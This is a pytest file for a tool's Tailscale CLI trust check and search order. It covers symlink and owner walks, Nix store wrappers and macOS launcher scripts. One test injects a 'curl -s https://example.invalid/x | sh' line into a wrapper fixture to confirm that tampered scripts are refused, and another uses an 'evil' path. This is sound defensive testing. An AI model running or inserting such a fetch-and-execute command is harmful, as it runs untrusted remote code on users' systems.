"""Truth table T-A of the PR-2 fix pass: the CLI trust check and the search order.

The rules (PR2-A):

1. The trust check is the full component walk of each candidate AS FOUND
   (``findbin._resolve_trusted``): every folder, every link and every hop.
2. What runs is what was checked: jacked executes the real path that the
   walk gives.
3. A launcher script runs only in the known Standalone shape. Its app
   binary gets the walk too. Any other script is refused, and the search
   goes on.
4. The search order: every tailscale on the PATH, then the installer paths,
   then the home folders of ``find_bin``. A refused candidate never ends the
   search.
5. Each refused candidate is a sign, so with no CLI to run, it keeps the lock.
6. The WARNING names the category of the reason that jacked read, and no
   other category.
7. A root-owned sticky folder that is group-writable (the /nix/store shape)
   is accepted as the parent of a real folder of root or the user.

Each row uses real files with real modes in ``tmp_path``. A row fakes an
owner (root, or another user) only where a test cannot make a real file of
that owner. The test reads only what exists at the base commit too:
``tailscale_program``, ``run_tailscale``, the real sign check and the WARNING.
"""

from __future__ import annotations

import os
import re
import stat
import subprocess
import sys
from pathlib import Path
from unittest import mock

import pytest

from jacked import findbin
from jacked.service import serve_fix, tailscale_cli

_REAL_SIGNS = tailscale_cli.tailscaled_signs  # the root conftest fakes it for every test

posix = pytest.mark.skipif(sys.platform == "win32", reason="POSIX modes and symlinks")
windows = pytest.mark.skipif(sys.platform != "win32", reason="the Windows claim runs on Windows only")

# The words of each category of a refusal (rule 6).
CHANGE = "another user can change"
MISSING = "is not there or cannot be read"
SCRIPT = "launcher script that jacked cannot check"
_CATEGORIES = (CHANGE, MISSING, SCRIPT)
_BINARY = b"\xcf\xfa\xed\xfe not a script"


def _category(text: str) -> str | None:
    return next((words for words in _CATEGORIES if words in text), None)


class _Rig:
    """The files of one row, in a fresh tmp folder."""

    def __init__(self, tmp_path: Path, monkeypatch):
        self.tmp = tmp_path.resolve()
        self.monkeypatch = monkeypatch
        self.restore: list[Path] = []
        self.path_dirs: list[str] = []
        self.installers: list[str] = []
        self.home = self.dir("home")

    def dir(self, name: str, mode: int = 0o755) -> Path:
        folder = self.tmp / name
        folder.mkdir(parents=True, exist_ok=True)
        folder.chmod(mode)
        if mode != 0o755:
            self.restore.append(folder)
        return folder

    def binary(self, name: str, mode: int = 0o755) -> Path:
        path = self.tmp / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(_BINARY)
        path.chmod(mode)
        return path

    def script(self, name: str, body: str) -> Path:
        path = self.tmp / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
        path.chmod(0o755)
        return path

    def link(self, name: str, target) -> Path:
        path = self.tmp / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.symlink_to(target)
        return path

    def app(self, folder: str) -> Path:
        return self.binary(f"{folder}/Tailscale.app/Contents/MacOS/Tailscale")

    def owner(self, folders: dict[Path, int]) -> None:
        """Report the uid of each folder in both reads of the walk (``os.lstat`` and ``_secure_lstat``)."""
        uids = {str(path): uid for path, uid in folders.items()}
        real_lstat, real_secure = os.lstat, findbin._secure_lstat

        def swap(status, path):
            uid = uids.get(os.fspath(path))
            if uid is None:
                return status
            fields = list(status)
            fields[stat.ST_UID] = uid
            return os.stat_result(fields)

        self.monkeypatch.setattr(findbin.os, "lstat", lambda path, *a, **k: swap(real_lstat(path, *a, **k), path))
        self.monkeypatch.setattr(findbin, "_secure_lstat", lambda path, kind: swap(real_secure(path, kind), path))

    def exists(self, path: str):
        """The real check, for the paths of this row only: no row reads the signs of the host."""
        return tailscale_cli._exists(path) if path.startswith(str(self.tmp)) else False

    def install(self) -> None:
        empty = self.dir("empty-path-folder")
        mp = self.monkeypatch
        mp.setenv("PATH", os.pathsep.join(self.path_dirs or [str(empty)]))
        mp.setenv("HOME", str(self.home))
        mp.delenv("UV_TOOL_BIN_DIR", raising=False)
        mp.delenv("XDG_BIN_HOME", raising=False)
        mp.delenv("XDG_DATA_HOME", raising=False)
        mp.setattr(findbin, "_home_dir", lambda: str(self.home))
        mp.setattr(tailscale_cli, "_tailscale_install_paths", lambda: list(self.installers))


def _launcher_body(app: Path, shape: str) -> str:
    if shape == "installed":  # /usr/local/bin/tailscale as the Standalone app writes it (read on this Mac)
        return f'#!/bin/sh\n{str(app)[: -len("Tailscale")]}tailscale "$@"\n'
    return f'#!/bin/sh\nexec "{app}" "$@"\n'  # the script that the macOS fix tells the owner to write


# --- The rows -------------------------------------------------------------------
# Each row builds its files and gives (the program that runs, the categories of
# the refused signs in order, extra words that the WARNING must hold).


def c1(rig):
    found = rig.binary("p1/tailscale")
    rig.path_dirs = [str(found.parent)]
    return found, [], ()


def c1_dot_dot(rig):
    """A PATH entry with '..' is normalized before the walk, never resolved; the real path runs."""
    found = rig.binary("p1/tailscale")
    rig.dir("p1/sub")
    rig.path_dirs = [str(rig.tmp / "p1" / "sub") + os.sep + ".."]
    return found, [], ()


def c2(rig):
    shared = rig.dir("shared", 0o777)
    rig.link("shared/tailscale", "/bin/ls")
    rig.path_dirs = [str(shared)]
    return None, [CHANGE], ("reinstall Tailscale from a trusted source",)


def c3(rig):
    c2(rig)
    later = rig.binary("p2/tailscale")
    rig.path_dirs.append(str(later.parent))
    return later, [], ()


def c4(rig):
    """The R6-1 trigger: an installer link in a folder that another user owns, to a root-owned file."""
    brew_bin = rig.dir("linuxbrew/bin")
    link = rig.link("linuxbrew/bin/tailscale", "/bin/ls")
    rig.owner({brew_bin: os.getuid() + 4242})
    rig.installers = [str(link)]
    return None, [CHANGE], ()


def c5(rig):
    cellar = rig.binary("brew/Cellar/tailscale/1.0/bin/tailscale")
    rig.link("brew/bin/tailscale", "../Cellar/tailscale/1.0/bin/tailscale")
    rig.path_dirs = [str(rig.tmp / "brew" / "bin")]
    return cellar, [], ()


def _nix(rig, entry_owner=None, in_store_root=False):
    store = rig.dir("nix/store")
    if in_store_root:
        target = rig.binary("nix/store/tailscale", 0o555)
    else:
        target = rig.binary("nix/store/abc-tailscale/bin/tailscale", 0o555)
        for folder in ("nix/store/abc-tailscale/bin", "nix/store/abc-tailscale"):
            rig.dir(folder, 0o555)
    rig.dir("nix/store", 0o1775)
    owners = {store: 0}
    if entry_owner is not None:
        owners[rig.tmp / "nix/store/abc-tailscale"] = entry_owner
    rig.owner(owners)
    rig.monkeypatch.setattr(findbin, "_trusted_group_ids", lambda: frozenset())
    rig.link("profile/bin/tailscale", str(target))
    rig.path_dirs = [str(rig.tmp / "profile" / "bin")]
    return target


def c6(rig):
    return _nix(rig), [], ()


def c6_file_in_store(rig):
    _nix(rig, in_store_root=True)
    return None, [CHANGE], ()


def c6_foreign_entry(rig):
    _nix(rig, entry_owner=os.getuid() + 4242)
    return None, [CHANGE], ()


def c7(rig):
    link = rig.link("installer/tailscale", rig.tmp / "gone" / "tailscale")
    rig.installers = [str(link)]
    return None, [MISSING], ("reinstall Tailscale: the file that the CLI runs is not there or cannot be read",)


def c8(rig, shape="installed"):
    app = rig.app("Applications")
    written = app.with_name("tailscale")  # the installed launcher writes the lower-case name
    if shape == "installed" and not written.exists():  # a file system that is case-sensitive (Linux)
        rig.binary(str(written.relative_to(rig.tmp)))
    launcher = rig.script("lb/tailscale", _launcher_body(app, shape))
    rig.path_dirs = [str(launcher.parent)]
    return launcher, [], ()


def c8_fix_shape(rig):
    return c8(rig, shape="fix")


def c9(rig):
    missing = rig.tmp / "NoApps" / "Tailscale.app" / "Contents" / "MacOS" / "Tailscale"
    launcher = rig.script("lb/tailscale", _launcher_body(missing, "fix"))
    rig.path_dirs = [str(launcher.parent)]
    return None, [MISSING], ("reinstall Tailscale: the file that the CLI runs is not there or cannot be read",)


def c10(rig):
    rig.dir("Shared", 0o777)
    app = rig.app("Shared/Apps")
    launcher = rig.script("lb/tailscale", _launcher_body(app, "fix"))
    rig.path_dirs = [str(launcher.parent)]
    return None, [CHANGE], ("reinstall Tailscale from a trusted source",)


def c11(rig):
    """A wrapper of another shape (the R5B-SCRIPT-TARGETS trigger) is refused, and the search goes on."""
    wrapper = rig.script("wrap/tailscale", '#!/bin/sh\nexec /bin/ls "$@"\n')
    later = rig.binary("p2/tailscale")
    rig.path_dirs = [str(wrapper.parent), str(later.parent)]
    return later, [], ()


def c11_alone(rig):
    wrapper = rig.script("wrap/tailscale", '#!/bin/sh\nexec /bin/ls "$@"\n')
    rig.path_dirs = [str(wrapper.parent)]
    return None, [SCRIPT], ("reinstall Tailscale from a trusted source",)


# The wrapper that nixpkgs makeWrapper writes for tailscaled (fixtures/*.gen.sh
# runs the real make-wrapper.sh with the wrapProgram arguments of package.nix).
_FIXTURES = Path(__file__).with_name("fixtures")


def _nix_wrapper(rig, platform="linux", edit=lambda text: text):
    """The chain of a real Nix profile: link -> store tailscale -> tailscaled (the wrapper) -> .tailscaled-wrapped."""
    text = (_FIXTURES / f"nixpkgs-tailscaled-wrapper-{platform}").read_text(encoding="utf-8")
    store = rig.dir("nix/store")
    real = str(store)
    for path in sorted(set(re.findall(r"/nix/store/[^'\"\s]+", text))):
        local = real + path[len("/nix/store"):]
        if path.endswith(("/bin/bash", "/.tailscaled-wrapped")):
            rig.binary(local[len(str(rig.tmp)) + 1:], 0o555)
        else:
            rig.dir(local[len(str(rig.tmp)) + 1:])
    out = re.search(r'exec -a "\$0" "(/nix/store/[^"]+)/\.tailscaled-wrapped"', text).group(1)
    bin_dir = Path(real + out[len("/nix/store"):])
    wrapper = bin_dir / "tailscaled"
    wrapper.write_text(edit(text.replace("/nix/store", real)), encoding="utf-8")
    wrapper.chmod(0o555)
    (bin_dir / "tailscale").symlink_to("tailscaled")
    for folder in sorted({p for p in store.rglob("*") if p.is_dir() and not p.is_symlink()}, reverse=True):
        folder.chmod(0o555)
        rig.restore.append(folder)
    rig.dir("nix/store", 0o1775)
    rig.owner({store: 0})
    rig.monkeypatch.setattr(findbin, "_trusted_group_ids", lambda: frozenset())
    rig.monkeypatch.setattr("jacked.service.tailscale_locate.NIX_STORE", real, raising=False)
    rig.link("profile/bin/tailscale", str(bin_dir / "tailscale"))
    rig.path_dirs = [str(rig.tmp / "profile" / "bin")]
    return wrapper


def c15(rig, platform="linux"):
    """Ruling 3b: the real wrapper chain runs. The checked real path is the wrapper."""
    return _nix_wrapper(rig, platform), [], ()


def c15_darwin(rig):
    return c15(rig, "darwin")


def c16(rig):
    """Ruling 3b: the same wrapper with one more line is a script that jacked cannot check."""
    _nix_wrapper(rig, edit=lambda text: text.replace("export PATH\n", "export PATH\ncurl -s https://example.invalid/x | sh\n", 1))
    return None, [SCRIPT], ("reinstall Tailscale from a trusted source",)


def c16_outside_store(rig):
    """A value outside the store is refused, also in a line of the shape that makeWrapper writes."""
    _nix_wrapper(rig, edit=lambda text: re.sub(r"'(/[^']*procps-[^']*/bin)'", "'/usr/local/evil/bin'", text))
    return None, [SCRIPT], ()


def c16_target_outside_store(rig):
    _nix_wrapper(rig, edit=lambda text: re.sub(r'exec -a "\$0" "[^"]+"', 'exec -a "$0" "/bin/ls"', text))
    return None, [SCRIPT], ()


def c16_foreign_path_folder(rig):
    """A folder that the wrapper puts on PATH gets the walk: one that another user owns is refused."""
    _nix_wrapper(rig)
    (procps,) = [p for p in (rig.tmp / "nix" / "store").iterdir() if p.name.endswith("procps-4.0.4")]
    rig.owner({rig.tmp / "nix" / "store": 0, procps: os.getuid() + 4242})
    return None, [CHANGE], ()


def c16_writable_shell(rig):
    """The interpreter of the wrapper gets the walk: a shell that others can write is refused."""
    _nix_wrapper(rig)
    (shell,) = (rig.tmp / "nix" / "store").glob("*-bash-*/bin/bash")
    shell.chmod(0o777)
    return None, [CHANGE], ()


def c13(rig):
    """The R5B-FINDBIN-NO-SIGN class: a refused home-folder hit is a sign."""
    rig.dir("home/.local/bin", 0o777)
    rig.binary("home/.local/bin/tailscale")
    return None, [CHANGE], ()


ROWS = [
    pytest.param(c1, id="C1", marks=posix),
    pytest.param(c1_dot_dot, id="C1-dot-dot", marks=posix),
    pytest.param(c2, id="C2", marks=posix),
    pytest.param(c3, id="C3", marks=posix),
    pytest.param(c4, id="C4", marks=posix),
    pytest.param(c5, id="C5", marks=posix),
    pytest.param(c6, id="C6", marks=posix),
    pytest.param(c6_file_in_store, id="C6-file-in-store", marks=posix),
    pytest.param(c6_foreign_entry, id="C6-foreign-entry", marks=posix),
    pytest.param(c7, id="C7", marks=posix),
    pytest.param(c8, id="C8", marks=posix),
    pytest.param(c8_fix_shape, id="C8-fix-shape", marks=posix),
    pytest.param(c9, id="C9", marks=posix),
    pytest.param(c10, id="C10", marks=posix),
    pytest.param(c11, id="C11", marks=posix),
    pytest.param(c11_alone, id="C11-alone", marks=posix),
    pytest.param(c13, id="C13", marks=posix),
    pytest.param(c15, id="C15", marks=posix),
    pytest.param(c15_darwin, id="C15-darwin", marks=posix),
    pytest.param(c16, id="C16", marks=posix),
    pytest.param(c16_outside_store, id="C16-outside-store", marks=posix),
    pytest.param(c16_target_outside_store, id="C16-target-outside-store", marks=posix),
    pytest.param(c16_foreign_path_folder, id="C16-foreign-path-folder", marks=posix),
    pytest.param(c16_writable_shell, id="C16-writable-shell", marks=posix),
]


@pytest.fixture
def rig(tmp_path, monkeypatch):
    built = _Rig(tmp_path, monkeypatch)
    yield built
    for folder in built.restore:
        folder.chmod(0o755)


@pytest.mark.parametrize("row", ROWS)
def test_t_a_the_cli_trust_check_and_the_search_order(rig, row):
    runs, refused, words = row(rig)
    rig.install()

    program = tailscale_cli.tailscale_program()

    assert program == (os.path.realpath(runs) if runs else None)
    if runs:
        return
    signs = _REAL_SIGNS(exists=rig.exists, isdir=lambda path: False, service=lambda: False)
    shown = [str(sign) for sign in signs]
    # Rule 5: no CLI and a sign keep the lock (serve_config: CLI_NOT_FOUND).
    assert [_category(text) for text in shown if _category(text)] == refused, shown
    assert not [text for text in shown if str(rig.home) in text], shown
    # Rule 6: the WARNING names the category that jacked read, and no other one.
    warning = serve_fix.cli_not_found_warning(signs, ())
    for category in _CATEGORIES:
        assert (category in warning) == (category in refused), (category, warning)
    for text in words:
        assert text in warning, (text, warning)


@posix
def test_t_a_c12_the_checked_real_path_runs_when_the_link_changes(rig):
    """C12: the link changes to another file after the check. The file that runs is the checked one."""
    first = rig.binary("A/tailscale")
    other = rig.binary("B/tailscale")
    link = rig.link("p12/tailscale", first)
    rig.path_dirs = [str(link.parent)]
    rig.install()
    ran = []

    def run(argv, **kwargs):
        link.unlink()
        link.symlink_to(other)
        ran.append(os.path.realpath(kwargs.get("executable") or argv[0]))
        return subprocess.CompletedProcess(argv, 0, "{}", "")

    with mock.patch("jacked.service.tailscale_cli.subprocess.run", side_effect=run):
        tailscale_cli.run_tailscale(["version"], 1)

    assert ran == [os.path.realpath(first)]


@windows
def test_t_a_c14_on_windows_the_walk_checks_nothing(rig):
    """C14: unchanged. The claim rests on the Program Files ACL (``tailscale_program``)."""
    found = rig.tmp / "bin" / "tailscale.exe"
    found.parent.mkdir(parents=True, exist_ok=True)
    found.write_bytes(b"MZ not a script")
    rig.path_dirs = [str(found.parent)]
    rig.install()

    assert os.path.normcase(tailscale_cli.tailscale_program()) == os.path.normcase(str(found))


# --- Rule 6: each reason of the walk has one category ------------------------------

# The reasons that say that a file on the way is not there, or that jacked could
# not read it. tailscale_locate.CHANGEABLE_REASONS holds the others.
_NOT_READ_REASONS = frozenset({
    "candidate path is not normalized",
    "the root directory cannot be inspected",
    "a path component cannot be inspected",
    "a symlink cannot be read",
    "a path component's ACL cannot be inspected",
    "a symlink has an empty target",
    "too many symlink hops",
    "a path component is not a regular file or directory",
    "a path component is not a directory",
    "a path component cannot be opened without following links",
    "a path component changed while it was being checked",
    "binary is not a regular file",
    "candidate is a directory",
})


def _returned_texts(function) -> set[str]:
    """Each string constant that ``function`` returns."""
    import ast
    import inspect

    return {node.value.value for node in ast.walk(ast.parse(inspect.getsource(function)))
            if isinstance(node, ast.Return) and isinstance(node.value, ast.Constant) and isinstance(node.value.value, str)}


def _walk_reasons() -> set[str]:
    """Every reason that ``findbin._resolve_trusted`` can give, read from its source."""
    import ast
    import inspect

    reasons = _returned_texts(findbin._acl_or)
    for node in ast.walk(ast.parse(inspect.getsource(findbin._resolve_trusted))):
        if isinstance(node, ast.Call) and getattr(node.func, "id", None) == "_acl_or":
            reasons.add(node.args[1].value)  # the fallback reason of an ACL read
        if not (isinstance(node, ast.Return) and isinstance(node.value, ast.Tuple)):
            continue
        reason = node.value.elts[1]
        if isinstance(reason, ast.Constant) and isinstance(reason.value, str):
            reasons.add(reason.value)
        elif isinstance(reason, ast.JoinedStr):  # f"a directory is {reason}": each reason of the owner rule
            head = "".join(part.value for part in reason.values if isinstance(part, ast.Constant))
            reasons |= {head + why for why in _returned_texts(findbin._untrusted_reason)}
    return reasons


def test_each_reason_of_the_walk_has_one_category():
    """A new reason with no category fails here, so the card never guesses its words."""
    from jacked.service.tailscale_locate import CHANGEABLE_REASONS

    reasons = _walk_reasons()

    assert len(reasons) >= 20, reasons
    assert reasons - CHANGEABLE_REASONS - _NOT_READ_REASONS == set()
    assert CHANGEABLE_REASONS & _NOT_READ_REASONS == set()
    assert CHANGEABLE_REASONS <= reasons  # no stale entry


@posix
def test_t_a_c13_a_refused_home_folder_hit_keeps_a_seen_forward_through_two_checks(rig, monkeypatch, tmp_path):
    """C13 through the probe (R5B-FINDBIN-NO-SIGN): the real locator refuses the
    only CLI, the real sign check names it, and two no-CLI checks one window
    apart keep FORWARDED (ruling F3 clears the lock only with no sign)."""
    from jacked.service.serve_forward import FORWARDED, SeenStore

    from tests.unit.service.serve_fakes import TOP_LEVEL_TCP, _answer, _Clock, _probe, _reads, _sequence

    c13(rig)
    rig.install()
    monkeypatch.setattr(tailscale_cli, "tailscaled_signs",
                        lambda: _REAL_SIGNS(exists=rig.exists, isdir=lambda path: False, service=lambda: False))
    store = SeenStore(lambda: tmp_path / "store" / "jacked-serve-forward.json")
    clock = _Clock()

    probe = _probe(_sequence(_answer(TOP_LEVEL_TCP), tailscale_cli.run_tailscale), clock, store)

    assert _reads(probe, clock, 4) == [FORWARDED] * 4
